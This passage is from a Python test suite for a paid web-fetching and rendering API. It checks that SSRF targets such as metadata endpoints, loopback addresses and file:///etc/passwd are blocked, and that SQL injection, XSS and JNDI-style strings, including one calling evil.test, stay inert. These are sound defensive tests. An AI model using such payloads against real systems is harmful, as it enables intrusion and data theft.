        "http://[::1]/": "ssrf_blocked",
        "http://[::ffff:127.0.0.1]/": "ssrf_blocked",
        "http://0.0.0.0/": "ssrf_blocked",
        "http://localhost/": "ssrf_blocked",
        "http://localhost.:80/": "ssrf_blocked",
        "http://metadata.google.internal/": "ssrf_blocked",
        "http://192.168.1.1/": "ssrf_blocked",
        "http://10.0.0.1/": "ssrf_blocked",
        "http://172.16.0.1/": "ssrf_blocked",
        "http://100.64.0.1/": "ssrf_blocked",
        "http://public.test:8080/": "ssrf_blocked",
        "http://public.test:22/": "ssrf_blocked",
        "https://user:pass@public.test/": "invalid_url",
        "https://evil.test/xhr": "ssrf_blocked",
        "https://meta.test/fetch": "ssrf_blocked",
        "https://private.test/": "ssrf_blocked",
        "https://mixed.test/": "ssrf_blocked",
        "https://v6local.test/": "ssrf_blocked",
        "https://empty.test/": "host_unresolved",
        "http://public.test@127.0.0.1/": "invalid_url",
    }
    for url, expected_reason in blocked.items():
        allowed, reason = await guard.check_http_url(url)
        assert allowed is False, url
        if expected_reason == "ssrf_blocked":
            assert reason in ("ssrf_blocked", "host_unresolved"), (url, reason)
            # A public-looking hostname that resolves to a private IP must never be "ok".
            assert reason != "ok"
        else:
            assert reason == expected_reason, (url, reason)

    # Malformed URLs never raise out of the guard; they are rejected cleanly.
    for malformed in ("http://[::1/", "http://[bad", "https://exa mple.com/", "http://", "://missing-scheme"):
        allowed, reason = await guard.check_http_url(malformed)
        assert allowed is False and reason != "ok", (malformed, reason)
    assert await guard.check_http_url("http://[::1/") == (False, "invalid_url")

    # DNS rebinding between two checks of the same hostname: the second check sees 127.0.0.1.
    table["rebind.test"] = ["127.0.0.1"]
    allowed, reason = await guard.check_http_url("https://rebind.test/app")
    assert allowed is False and reason == "ssrf_blocked"

    # Every call re-resolves: a hostname that was public can turn private at any time.
    table["evil.test"] = ["93.184.216.34"]
    assert await guard.check_http_url("https://evil.test/") == (True, "ok")
    table["evil.test"] = ["169.254.169.254"]
    assert await guard.check_http_url("https://evil.test/") == (False, "ssrf_blocked")


async def test_safe_browser_proxy_blocks_private_and_forwards_pinned_public_targets() -> None:
    table: dict[str, list[str]] = {
        "public.test": ["93.184.216.34"],
        "private.test": ["10.1.3.0"],
        "rebind.test": ["127.0.0.1"],
    }
    proxy = SafeBrowserProxy(make_resolver({}, mutable=table), connect_timeout=1.0)
    port = await proxy.start()
    opened: list[tuple[str, int]] = []

    class FakeUpstreamWriter:
        def __init__(self) -> None:
            self.data = bytearray()
            self.closed = False

        def write(self, chunk: bytes) -> None:
            self.data.extend(chunk)

        async def drain(self) -> None:
            return None

        def close(self) -> None:
            self.closed = True

    async def raw_exchange(payload: bytes) -> bytes:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(payload)
            await writer.drain()
            return await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()

    async def raw_read_exact(payload: bytes, expected: int) -> bytes:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(payload)
            await writer.drain()
            return await asyncio.wait_for(reader.readexactly(expected), timeout=2.0)
        finally:
            writer.close()

    try:
        for target, expected_code in (
            ("private.test:443", b"403"),
            ("rebind.test:443", b"403"),
            ("127.0.0.1:443", b"403"),
            ("169.254.169.254:443", b"403"),
            ("localhost:443", b"403"),
            ("[::1]:443", b"403"),
            ("public.test:22", b"403"),
            ("public.test:8080", b"403"),
            ("public.test", b"403"),
            ("public.test:443@127.0.0.1", b"403"),
            ("user@public.test:443", b"403"),
            ("/etc/passwd:443", b"403"),
            ("public.test:notaport", b"403"),
        ):
            data = await raw_exchange(f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode("latin-1"))
            assert expected_code in data[:20], (target, data[:80])
            assert opened == [], target

        for request_line in (
            "GET http://127.0.0.1/secret HTTP/1.1",
            "GET http://169.254.169.254/latest/meta-data/ HTTP/1.1",
            "GET http://private.test/ HTTP/1.1",
            "GET http://rebind.test/ HTTP/1.1",
            "GET http://localhost/ HTTP/1.1",
            "GET http://public.test:8080/ HTTP/1.1",
            "GET https://public.test/ HTTP/1.1",
            "GET file:///etc/passwd HTTP/1.1",
            "TRACE http://public.test/ HTTP/1.1",
        ):
            data = await raw_exchange(f"{request_line}\r\nHost: x\r\n\r\n".encode("latin-1"))
            assert b" 403 " in data[:20], (request_line, data[:80])
            assert opened == [], request_line

        # Malformed proxy requests are rejected without touching the network.
        data = await raw_exchange(b"NOT A VALID REQUEST LINE\r\n\r\n")
        assert b"400" in data[:20] or b"403" in data[:20]
        data = await raw_exchange(b"BROKEN\r\n\r\n")
        assert b"400" in data[:20]

        # Allowed CONNECT: resolves the validated public IP and pins the upstream connection.
        async def fake_upstream(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
            opened.append((ip, upstream_port))
            reader = asyncio.StreamReader()
            reader.feed_data(b"pong")
            reader.feed_eof()
            return reader, FakeUpstreamWriter()

        proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
        expected_head = b"HTTP/1.1 200 Connection Established\r\n\r\n"
        response = await raw_read_exact(
            b"CONNECT public.test:443 HTTP/1.1\r\nHost: public.test:443\r\n\r\n", len(expected_head) + 4
        )
        assert response == expected_head + b"pong"
        assert opened == [("93.184.216.34", 443)]
        await asyncio.sleep(0.02)

        # Allowed plain HTTP GET: absolute URI is rewritten to origin-form, hop headers stripped.
        opened.clear()
        upstream_writer = FakeUpstreamWriter()

        async def fake_upstream_http(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
            opened.append((ip, upstream_port))
            nonlocal upstream_writer
            upstream_writer = FakeUpstreamWriter()
            reader = asyncio.StreamReader()
            reader.feed_data(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nhi")
            reader.feed_eof()
            return reader, upstream_writer

        proxy._open_upstream = fake_upstream_http  # type: ignore[method-assign]
        raw_response = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nhi"
        response = await raw_read_exact(
            (
                "GET http://public.test/path?x=1 HTTP/1.1\r\n"
                "Host: public.test\r\n"
                "Proxy-Connection: keep-alive\r\n"
                "Proxy-Authorization: Basic c2VjcmV0\r\n"
                "X-Test: 1\r\n\r\n"
            ).encode("latin-1"),
            len(raw_response),
        )
        assert response == raw_response
        assert opened == [("93.184.216.34", 80)]
        forwarded = bytes(upstream_writer.data)
        assert forwarded.startswith(b"GET /path?x=1 HTTP/1.1\r\n")
        assert b"X-Test: 1" in forwarded
        assert b"Proxy-Connection" not in forwarded and b"Proxy-Authorization" not in forwarded
        assert b"Connection: close\r\n" in forwarded
        # The upstream port-80 socket is closed as soon as the first response is forwarded.
        assert upstream_writer.closed is True
        await asyncio.sleep(0.02)

        # DNS rebinding: the hostname was public when checked above, then flipped to 127.0.0.1.
        opened.clear()
        table["public.test"] = ["127.0.0.1"]
        data = await raw_exchange(b"CONNECT public.test:443 HTTP/1.1\r\n\r\n")
        assert b"403" in data[:20] and opened == []
    finally:
        await proxy.close()


class FakePlaywrightRoute:
    def __init__(self, url: str, resource_type: str = "fetch") -> None:
        self.request = SimpleNamespace(url=url, resource_type=resource_type)
        self.continued = False
        self.aborted: str | None = None

    async def continue_(self) -> None:
        self.continued = True

    async def abort(self, reason: str) -> None:
        self.aborted = reason


class FakeWebSocketRoute:
    def __init__(self) -> None:
        self.closed = False

    async def close(self) -> None:
        self.closed = True


class FakePlaywrightHarness:
    """One configurable fake of ``playwright.async_api.async_playwright().chromium``.

    Config keys: ``html``, ``final_url``, ``status``, ``no_response``, ``goto_error``,
    ``content_error``, ``launch_error``, ``context_error``, ``enter_error``. Pass
    ``harness.factory`` as ``playwright_factory`` and inspect the recorded attributes.
    """

    def __init__(self, config: dict[str, Any] | None = None) -> None:
        self.config: dict[str, Any] = dict(config or {})
        self.entered = False
        self.exited = False
        self.enter_count = 0
        self.exit_count = 0
        self.launch_kwargs: dict[str, Any] = {}
        self.launch_history: list[dict[str, Any]] = []
        self.context_kwargs: dict[str, Any] = {}
        self.routes: dict[str, Any] = {}
        self.websocket_handlers: dict[str, Any] = {}
        self.init_scripts: list[str] = []
        self.goto_calls: list[dict[str, Any]] = []
        self.page_url = ""
        self.closed_browser = False
        self.closed_context = False
        self.page: Any = None
        self.launches: list[Any] = []
        self.contexts: list[Any] = []
        self.browser_closes = 0
        self.context_closes = 0
        self.active_gotos = 0
        self.max_active_gotos = 0
        self.content_calls = 0
        self.evaluate_calls = 0
        self.evaluated_expressions: list[str] = []
        self.isolated_expressions: list[str] = []
        self.cdp_commands: list[tuple[str, dict[str, Any]]] = []
        self.cdp_sessions: list[Any] = []
        self.cdp_detached = 0

    def factory(self) -> "FakePlaywrightHarness":
        return self

    async def __aenter__(self) -> Any:
        if self.config.get("enter_error") is not None:
            raise self.config["enter_error"]
        self.entered = True
        self.enter_count += 1
        harness = self

        class _Page:
            def __init__(self, context: Any) -> None:
                self.url = ""
                self.context = context

            async def goto(self, url: str, **goto_kwargs: Any) -> Any:
                harness.goto_calls.append({"url": url, **goto_kwargs})
                delay = harness.config.get("goto_delay")
                if delay:
                    harness.active_gotos += 1
                    harness.max_active_gotos = max(harness.max_active_gotos, harness.active_gotos)
                    try:
                        await asyncio.sleep(float(delay))
                    finally:
                        harness.active_gotos -= 1
                wait_event = harness.config.get("goto_wait_event")
                if wait_event is not None:
                    await wait_event.wait()
                hook = harness.config.get("on_goto")
                if callable(hook):
                    hook(self, harness)
                if harness.config.get("goto_error") is not None:
                    raise harness.config["goto_error"]
                self.url = harness.config.get("final_url") or url
                harness.page_url = self.url
                if harness.config.get("no_response"):
                    return None
                return SimpleNamespace(status=harness.config.get("status", 200))

            async def evaluate(self, expression: str) -> Any:
                # Page-world evaluation is no longer used for the DOM size guard.
                harness.evaluated_expressions.append(expression)
                harness.evaluate_calls += 1
                if harness.config.get("evaluate_error") is not None:
                    raise harness.config["evaluate_error"]
                hook = harness.config.get("on_evaluate")
                if callable(hook):
                    hook(self, harness)
                if "dom_size" in harness.config:
                    size = harness.config["dom_size"]
                    return size(self, harness) if callable(size) else size
                html = harness.config.get("html", JS_RENDERED_HTML)
                return len(html) if isinstance(html, str) else 0

            async def content(self) -> Any:
                harness.content_calls += 1
                if harness.config.get("content_error") is not None:
                    raise harness.config["content_error"]
                return harness.config.get("html", JS_RENDERED_HTML)

        class _CdpSession:
            async def send(self, method: str, params: dict[str, Any] | None = None) -> Any:
                harness.cdp_commands.append((method, dict(params or {})))
                if harness.config.get("cdp_send_error") is not None:
                    raise harness.config["cdp_send_error"]
                if method == "Page.getFrameTree":
                    return {"frameTree": {"frame": {"id": "main-frame"}}}
                if method == "Page.createIsolatedWorld":
                    return {"executionContextId": 42}
                if method == "Runtime.evaluate":
                    expression = str((params or {}).get("expression", ""))
                    harness.isolated_expressions.append(expression)
                    if harness.config.get("cdp_exception"):
                        return {"exceptionDetails": {"text": "boom"}}
                    if harness.config.get("evaluate_error") is not None:
                        raise harness.config["evaluate_error"]
                    if "cdp_dom_bytes" in harness.config:
                        size = harness.config["cdp_dom_bytes"]
                    elif "dom_size" in harness.config:
                        size = harness.config["dom_size"]
                    else:
                        html_text = str(harness.config.get("html", JS_RENDERED_HTML))
                        size = len(html_text.encode("utf-8"))
                    if callable(size):
                        size = size()
                    return {"result": {"type": "number", "value": size}}
                raise AssertionError(f"unexpected CDP method: {method}")

            async def detach(self) -> None:
                harness.cdp_detached += 1

        class _Context:
            def __init__(self, browser: Any) -> None:
                self.browser = browser
                self.cookies: dict[str, str] = {}
                self.storage: dict[str, str] = {}
                self.closed = False
                self.pages: list[Any] = []
                self.handlers: dict[str, list[Any]] = {}

            def on(self, event: str, handler: Any) -> None:
                self.handlers.setdefault(event, []).append(handler)
                if harness.config.get("enable_cdp", True):
                    async def new_cdp_session(_page: Any) -> Any:
                        error = harness.config.get("cdp_session_error")
                        if error is not None:
                            raise error
                        session = _CdpSession()
                        harness.cdp_sessions.append(session)
                        return session
                    self.new_cdp_session = new_cdp_session

            async def route(self, pattern: str, handler: Any) -> None:
                harness.routes[pattern] = handler

            async def route_web_socket(self, pattern: str, handler: Any) -> None:
                harness.websocket_handlers[pattern] = handler

            async def add_init_script(self, script: str) -> None:
                harness.init_scripts.append(script)

            async def new_page(self) -> Any:
                page = _Page(self)
                self.pages.append(page)
                harness.page = page
                return page

            async def close(self) -> None:
                self.closed = True
                harness.closed_context = True
                harness.context_closes += 1

        class _Browser:
            def __init__(self) -> None:
                self.connected = True
                self.closed = False
                self.handlers: dict[str, list[Any]] = {}
                self.contexts: list[Any] = []

            def is_connected(self) -> bool:
                return self.connected and not self.closed

            def on(self, event: str, handler: Any) -> None:
                self.handlers.setdefault(event, []).append(handler)

            def disconnect(self) -> None:
                self.connected = False
                for handler in self.handlers.get("disconnected", []):
                    handler(self)

            async def new_context(self, **kwargs: Any) -> Any:
                harness.context_kwargs = kwargs
                if harness.config.get("context_error") is not None:
                    raise harness.config["context_error"]
                context = _Context(self)
                self.contexts.append(context)
                harness.contexts.append(context)
                return context

            async def close(self) -> None:
                self.closed = True
                self.connected = False
                harness.closed_browser = True
                harness.browser_closes += 1

        class _Chromium:
            async def launch(self, **kwargs: Any) -> Any:
                harness.launch_kwargs = kwargs
                recorded = dict(kwargs)
                if isinstance(recorded.get("args"), list):
                    recorded["args"] = list(recorded["args"])
                harness.launch_history.append(recorded)
                if harness.config.get("launch_error") is not None:
                    raise harness.config["launch_error"]
                browser = _Browser()
                harness.launches.append(browser)
                return browser

        return SimpleNamespace(chromium=_Chromium())

    async def __aexit__(self, *args: Any) -> None:
        self.exited = True
        self.exit_count += 1


async def test_playwright_renderer_guards_every_request_and_uses_sandbox_flags(tmp_path: Path) -> None:
    table: dict[str, list[str]] = {
        "public.test": ["93.184.216.34"],
        "cdn.test": ["93.184.216.35"],
        "evil.test": ["127.0.0.1"],
        "meta.test": ["169.254.169.254"],
    }
    harness = FakePlaywrightHarness({"html": JS_RENDERED_HTML})
    created_proxies: list[SafeBrowserProxy] = []

    def proxy_factory(resolver: SafeResolver) -> SafeBrowserProxy:
        proxy = SafeBrowserProxy(resolver, connect_timeout=1.0)
        created_proxies.append(proxy)
        return proxy

    settings = make_settings(tmp_path, render_max_html_bytes=65_536)
    renderer = PlaywrightRenderer(
        settings, make_resolver({}, mutable=table), playwright_factory=harness.factory, proxy_factory=proxy_factory
    )
    rendered = await renderer.render("https://public.test/app", selectors={"price": ".price", "missing": ".absent"})
    assert rendered.requested_url == "https://public.test/app"
    assert rendered.url == "https://public.test/app"
    assert rendered.status_code == 200
    assert rendered.html == JS_RENDERED_HTML
    assert rendered.structured == {"price": "€19.99", "missing": None}
    assert rendered.render_time_ms >= 0

    # Pooled lifecycle: the per-request context and proxy are closed, while the warm
    # browser stays open until the renderer (or FastAPI lifespan shutdown) closes it.
    assert harness.entered is True and harness.exited is False
    assert harness.closed_browser is False and harness.closed_context is True
    assert len(created_proxies) == 1 and created_proxies[0]._server is None

    launch_kwargs = harness.launch_kwargs
    assert launch_kwargs["headless"] is True
    assert launch_kwargs["chromium_sandbox"] is True
    args = launch_kwargs["args"]
    assert "--proxy-server" not in " ".join(args)  # each context gets its own session proxy
    assert "--proxy-bypass-list=<-loopback>" not in args
    assert "--js-flags=--max-old-space-size=256" in args
    assert "--disable-dev-shm-usage" in args
    assert "--disable-gpu" in args
    # WebRTC bypasses the HTTP proxy over UDP, so both Chromium flags must be present.
    assert "--force-webrtc-ip-handling-policy=disable_non_proxied_udp" in args
    assert "--js-flags=--max-old-space-size=256" in args
    assert "--webrtc-ip-handling-policy=disable_non_proxied_udp" in args
    assert "--single-process" not in args and "--no-sandbox" not in args

    assert harness.context_kwargs["service_workers"] == "block"
    assert harness.context_kwargs["accept_downloads"] is False
    assert harness.context_kwargs["ignore_https_errors"] is False
    assert harness.context_kwargs["java_script_enabled"] is True
    assert harness.context_kwargs["permissions"] == []
    assert harness.context_kwargs["timezone_id"] == "UTC"
    assert harness.context_kwargs["proxy"] == {
        "server": f"http://127.0.0.1:{created_proxies[0].port}",
    }
    goto_call = harness.goto_calls[0]
    assert goto_call["url"] == "https://public.test/app"
    assert goto_call["wait_until"] == "networkidle"
    assert 5_500 <= goto_call["timeout"] <= 6_500

    assert "**/*" in harness.routes and "**" in harness.websocket_handlers
    init_script = " ".join(harness.init_scripts)
    assert "WebSocket" in init_script
    assert "RTCPeerConnection" in init_script and "webkitRTCPeerConnection" in init_script
    assert "RTCDataChannel" in init_script

    route_handler = harness.routes["**/*"]
    for url in ("https://public.test/data.json", "https://cdn.test/app.js", "http://public.test/img.png"):
        route = FakePlaywrightRoute(url)
        await route_handler(route)
        assert route.continued is True and route.aborted is None, url

    for url in (
        "http://127.0.0.1/secret",
        "http://localhost/",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::1]/",
        "http://public.test:8080/x",
        "file:///etc/passwd",
        "data:text/html,<script>alert(1)</script>",
        "javascript:alert(1)",
        "ws://public.test/socket",
        "wss://public.test/socket",
        "https://evil.test/xhr",
        "https://meta.test/fetch",
        "https://user:pass@public.test/",
    ):
        route = FakePlaywrightRoute(url)
        await route_handler(route)
        assert route.continued is False and route.aborted == "blockedbyclient", url

    websocket = FakeWebSocketRoute()
    await harness.websocket_handlers["**"](websocket)
    assert websocket.closed is True

    await renderer.close()
    assert harness.exited is True and harness.closed_browser is True


async def test_playwright_renderer_blocks_final_redirects_and_maps_errors(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"], "evil.test": ["127.0.0.1"]}

    async def render_with(cfg: dict[str, Any], *, selectors: dict[str, Any] | None = None) -> RenderedPage:
        harness = FakePlaywrightHarness(cfg)
        settings = make_settings(tmp_path, render_max_html_bytes=65_536)
        renderer = PlaywrightRenderer(settings, make_resolver({}, mutable=table), playwright_factory=harness.factory)
        try:
            return await renderer.render("https://public.test/app", selectors)
        finally:
            await renderer.close()

    # The page ends on a blocked URL after a redirect or script navigation.
    with pytest.raises(SSRFBlockedError):
        await render_with({"final_url": "http://127.0.0.1/admin"})
    with pytest.raises(SSRFBlockedError):
        await render_with({"final_url": "https://evil.test/landing"})
    # Blocked final URLs are rejected before extraction, even if the HTML looks valid.
    with pytest.raises(SSRFBlockedError):
        await render_with({"final_url": "http://169.254.169.254/latest/meta-data/"})

    with pytest.raises(UpstreamTimeoutError):
        await render_with({"goto_error": TimeoutError("Timeout 20000ms exceeded")})
    with pytest.raises(RenderError):
        await render_with({"goto_error": RuntimeError("net::ERR_FAILED")})
    with pytest.raises(FetchError) as exc_info:
        await render_with({"status": 404})
    assert exc_info.value.details.get("upstream_status") == 404
    with pytest.raises(RenderError):
        await render_with({"no_response": True})
    with pytest.raises(RenderError):
        await render_with({"content_error": RuntimeError("Target crashed")})
    with pytest.raises(RenderError):
        await render_with({"html": None})
    with pytest.raises(UpstreamTooLargeError):
        await render_with({"html": "<html><body>" + "a" * 70_000 + "</body></html>"})
    with pytest.raises(RenderUnavailableError):
        await render_with({"launch_error": RuntimeError("browser missing")})
    with pytest.raises(RenderUnavailableError):
        await render_with({"context_error": RuntimeError("context failed")})
    with pytest.raises(RenderUnavailableError):
        await render_with({"enter_error": RuntimeError("playwright failed")})


def test_expired_topup_invoice_cannot_be_activated(tmp_path: Path) -> None:
    settings = make_settings(tmp_path, invoice_expiry_seconds=600)
    clock = [1_700_000_000.0]
    backend = FakeLightningBackend(paid=False)
    app = make_app(
        settings,
        lightning_backend=backend,
        fetcher=FakeFetcher(),
        auditor=FakeAuditor(),
        now_fn=lambda: clock[0],
    )
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        assert challenge["invoice_expires_in_seconds"] == 600

        # One second after the invoice expiry an unsettled invoice cannot be activated.
        clock[0] += 601
        expired = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(challenge))
        assert expired.status_code == 401
        assert _strip_agent_fields(expired.json()) == UNAUTHORIZED_BODY
        assert app.state.store.prepaid_status(macaroon_payment_id(challenge)) is None
        assert app.state.store.total_sats == 0

        # Inside the invoice window activation works.
        backend.paid = True
        fresh = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        activated = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(fresh))
        assert activated.status_code == 200 and activated.json()["balance_sats"] == 100
        payment_id = macaroon_payment_id(fresh)

        # After the invoice expiry the activated macaroon still pays for calls inside its 30-day lifetime.
        clock[0] += 601
        paid = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"}, headers=auth_headers(fresh))
        assert paid.status_code == 200, paid.text
        assert paid.headers["x-l402-balance-remaining"] == "90"
        assert app.state.store.prepaid_balance(payment_id) == 90

        # Retrying the top-up call with the activated macaroon after the invoice expiry is
        # idempotent: it returns the active balance again with no new invoice or credit.
        retried = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(fresh))
        assert retried.status_code == 200, retried.text
        assert retried.json()["status"] == "active" and retried.json()["balance_sats"] == 90
        assert retried.headers["x-l402-balance-remaining"] == "90"
        assert "x-l402-paid-sats" not in retried.headers
        assert app.state.store.total_sats == 100


def test_discovery_topup_amounts_follow_catalog_constant(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import app.catalog as catalog_module
    import app.discovery as discovery_module

    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app) as client:
        monkeypatch.setattr(discovery_module, "TOPUP_AMOUNTS", (250, 1000))
        monkeypatch.setattr(catalog_module, "TOPUP_AMOUNTS", (250, 1000))
        plugin = client.get("/.well-known/ai-plugin.json").json()
        llms = client.get("/llms.txt").text
    assert "100 and 500 sats quick start" in plugin["description_for_model"]
    assert plugin["x-l402"]["prepaid"]["amounts_sats"] == [250, 1000]
    assert "250 or 1000 sats" in llms


async def test_playwright_missing_dependency_maps_to_unavailable(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setitem(sys.modules, "playwright", None)
    monkeypatch.setitem(sys.modules, "playwright.async_api", None)
    renderer = PlaywrightRenderer(make_settings(tmp_path), make_resolver({}))
    with pytest.raises(RenderUnavailableError):
        renderer._create_playwright()


# ---------------------------------------------------------------------------
# Security: structured extraction limits and selector validation
# ---------------------------------------------------------------------------


def test_extract_structured_data_limits_and_selector_validation() -> None:
    many = "".join(f'<h2 class="item">Item {index}</h2>' for index in range(70))
    long_text = "word " * 600
    html = f"""<html><body>
      <span class="price">  €19.99  </span>
      <div class="empty">   </div>
      {many}
      <p class="long">{long_text}</p>
      <ul><li class="entry">One <b>bold</b> text</li><li class="entry">Two</li></ul>
    </body></html>"""
    result = extract_structured_data(
        html,
        {
            "price": ".price",
            "missing": ".does-not-exist",
            "empty": ".empty",
            "items": ["h2.item"],
            "multi": ["h2.item:nth-child(2)", "li.entry"],
            "long": ".long",
        },
    )
    assert result["price"] == "€19.99"
    assert result["missing"] is None
    assert result["empty"] is None
    assert isinstance(result["items"], list) and len(result["items"]) == 20  # capped per selector
    assert result["items"][0] == "Item 0" and result["items"][-1] == "Item 19"
    assert result["multi"][:3] == ["One bold text", "Two", "Item 0"] or "One bold text" in result["multi"]
    assert len(result["multi"]) <= 50
    assert isinstance(result["long"], str) and len(result["long"]) <= 2000
    assert result["long"].endswith("word") or len(result["long"]) == 2000

    from app.models import RenderExtractRequest

    valid = RenderExtractRequest.model_validate(
        {
            "url": "https://example.com/app",
            "selectors": {
                "price": "h2.title",
                "ids": ["#price", "div[data-x='1']", "ul > li:nth-child(2)"],
                "a-b.c_1": "main article > p",
            },
        }
    )
    assert valid.selectors is not None and len(valid.selectors) == 3
    for selectors in (
        {"k": "div["},
        {"k": "div >> span"},
        {"k": ""},
        {"k": "x" * 201},
        {"k": "div\x00"},
        {"k": ["h2", "div["]},
        {"k": []},
        {f"k{i}": "div" for i in range(21)},
        {"bad key": "div"},
        {"bad!key": "div"},
        {"": "div"},
        {"k" * 65: "div"},
        {"k": ["div"] * 21},
        {"k": ["div"] * 4},
        {f"k{i}": "div" for i in range(6)},
        {"k": 5},
    ):
        with pytest.raises(ValidationError):
            RenderExtractRequest.model_validate({"url": "https://example.com/app", "selectors": selectors})


# ---------------------------------------------------------------------------
# Security: SQL injection, XSS and secret leakage
# ---------------------------------------------------------------------------


def test_sql_injection_payloads_are_inert_in_store_api_and_outputs(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    sqli_payloads = [
        "'; DROP TABLE payments;--",
        "1' OR '1'='1",
        "\" OR 1=1 --",
        "x'); DELETE FROM tokens; --",
        "'; ATTACH DATABASE '/tmp/evil.db' AS evil; --",
        "x' UNION SELECT payment_hash FROM tokens --",
        "<script>alert('xss')</script>",
        "{{7*7}} ${jndi:ldap://evil.test/a}",
    ]

    # Direct store calls with hostile identifiers are parameterized and inert.
    db = tmp_path / "direct.db"
    store = StateStore(db, 15.0)
    for index, payload in enumerate(sqli_payloads):
        payment_id = f"{payload}-{index}"
        assert store.reserve_token(
            payment_id=payment_id,
            payment_hash=payload,
            endpoint=payload,
            amount_sats=10,
            provider=payload,
        ) == "reserved"
        settled = store.settle_token(payment_id)
        assert settled is not None
        assert store.reserve_token(
            payment_id=payment_id, payment_hash=payload, endpoint=payload, amount_sats=10, provider=payload
        ) == "already_used"
    assert store.total_sats == 10 * len(sqli_payloads)
    conn = sqlite3.connect(str(db))
    try:
        tables = {row[0] for row in conn.execute("SELECT name FROM sqlite_master WHERE type = 'table'")}
        assert {"meta", "tokens", "payments", "prepaid_macaroons", "prepaid_holds", "prepaid_charges"} <= tables
        assert "free_calls" not in tables
        assert conn.execute("PRAGMA integrity_check").fetchone()[0] == "ok"
        assert "evil" not in tables
        assert conn.execute("SELECT COUNT(*) FROM payments").fetchone()[0] == len(sqli_payloads)
    finally:
        conn.close()
    ephemeral = sqlite3.connect(str(tmp_path / "ephemeral.db"))
    try:
        ephemeral_tables = {row[0] for row in ephemeral.execute("SELECT name FROM sqlite_master WHERE type = 'table'")}
        assert {"free_calls", "rate_limits", "metric_events", "daily_metrics"} <= ephemeral_tables
        assert "evil" not in ephemeral_tables
    finally:
        ephemeral.close()

    # API-level fuzzing: headers, search queries and selectors.
    settings = make_settings(tmp_path)
    fetcher = RoutingFetcher()
    renderer = FakeRenderer()
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor(), renderer=renderer)
    with caplog.at_level(logging.DEBUG):
        with TestClient(app) as client:
            for payload in sqli_payloads:
                health = client.get("/healthz", params={"q": payload}, headers={"User-Agent": payload, "X-Forwarded-For": payload, "CF-Connecting-IP": payload})
                assert health.status_code == 200
                missing = client.get("/v1/unknown/" + payload.replace("/", "_"))
                assert missing.status_code == 404
                bad_auth = client.post(
                    "/v1/clean-markdown",
                    json={"url": "https://example.com/article"},
                    headers={"Authorization": f"L402 {payload}:{payload}"},
                )
                assert bad_auth.status_code == 401
                assert _strip_agent_fields(bad_auth.json()) == UNAUTHORIZED_BODY
                assert app.state.store.total_sats == 0

            # Token survives hostile selectors, then still works with valid input.
            good_url = {"url": "https://example.com/app"}
            token = request_challenge(client, "/v1/render-extract", good_url)
            token_headers = auth_headers(token)
            for payload in sqli_payloads:
                bad_selector = client.post(
                    "/v1/render-extract",
                    json={"url": "https://example.com/app", "selectors": {payload[:60]: payload}},
                    headers=token_headers,
                )
                assert bad_selector.status_code == 422
                assert bad_selector.json()["error"] == "validation_error"
            assert renderer.calls == []
            ok_render = client.post("/v1/render-extract", json=good_url, headers=token_headers)
            assert ok_render.status_code == 200 and ok_render.headers["x-l402-paid-sats"] == "35"

            # Prepaid balance for web-search fuzzing: hostile queries are URL-encoded, never SQL.
            topup = request_challenge(client, "/v1/topup", {"amount_sats": 100})
            activated = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_headers(topup))
            assert activated.status_code == 200
            search_headers = auth_headers(topup)
            for payload in sqli_payloads[:4]:
                response = client.post("/v1/web-search", json={"query": payload, "max_results": 3}, headers=search_headers)
                assert response.status_code == 200, response.text
                assert response.json()["query"] == payload
                assert response.json()["result_count"] == 3
                assert response.headers["content-type"].startswith("application/json")
                assert response.headers["x-content-type-options"] == "nosniff"
                sent_url = fetcher.calls[-1]["url"]
                assert sent_url.startswith("https://html.duckduckgo.com/html/?q=")
                assert "DROP TABLE" not in sent_url
                assert "%3B" in sent_url or "%27" in sent_url or "%22" in sent_url or "%3C" in sent_url
            # 4 queries * 20 sats = 80 sats charged from 100.
            balance = app.state.store.prepaid_balance(macaroon_payment_id(topup))
            assert balance == 20

            # Macaroon input with SQLi / XSS text.
            for payload in sqli_payloads:
                r = client.post(
                    "/v1/clean-markdown",
                    json={"url": "https://example.com/article"},
                    headers={"Authorization": f"L402 {payload}:{TEST_PREIMAGE}"},
                )
                assert r.status_code == 401 and _strip_agent_fields(r.json()) == UNAUTHORIZED_BODY

            tables_after = {row["name"] for row in db_rows(tmp_path, "SELECT name FROM sqlite_master WHERE type = 'table'")}
            assert {"meta", "tokens", "payments", "prepaid_macaroons", "prepaid_holds", "prepaid_charges"} <= tables_after
            assert "free_calls" not in tables_after
            ephemeral_conn = sqlite3.connect(str(tmp_path / "ephemeral.db"))
            try:
                ephemeral_tables_after = {
                    row[0] for row in ephemeral_conn.execute("SELECT name FROM sqlite_master WHERE type = 'table'").fetchall()
                }
            finally:
                ephemeral_conn.close()
            assert {"free_calls", "metric_events", "daily_metrics"} <= ephemeral_tables_after

    conn = sqlite3.connect(str(tmp_path / "api_state.db"))
    try:
        assert conn.execute("PRAGMA integrity_check").fetchone()[0] == "ok"
    finally:
        conn.close()

    dump = db_dump(tmp_path)
    assert TEST_PREIMAGE not in dump
    assert TEST_SECRET not in dump
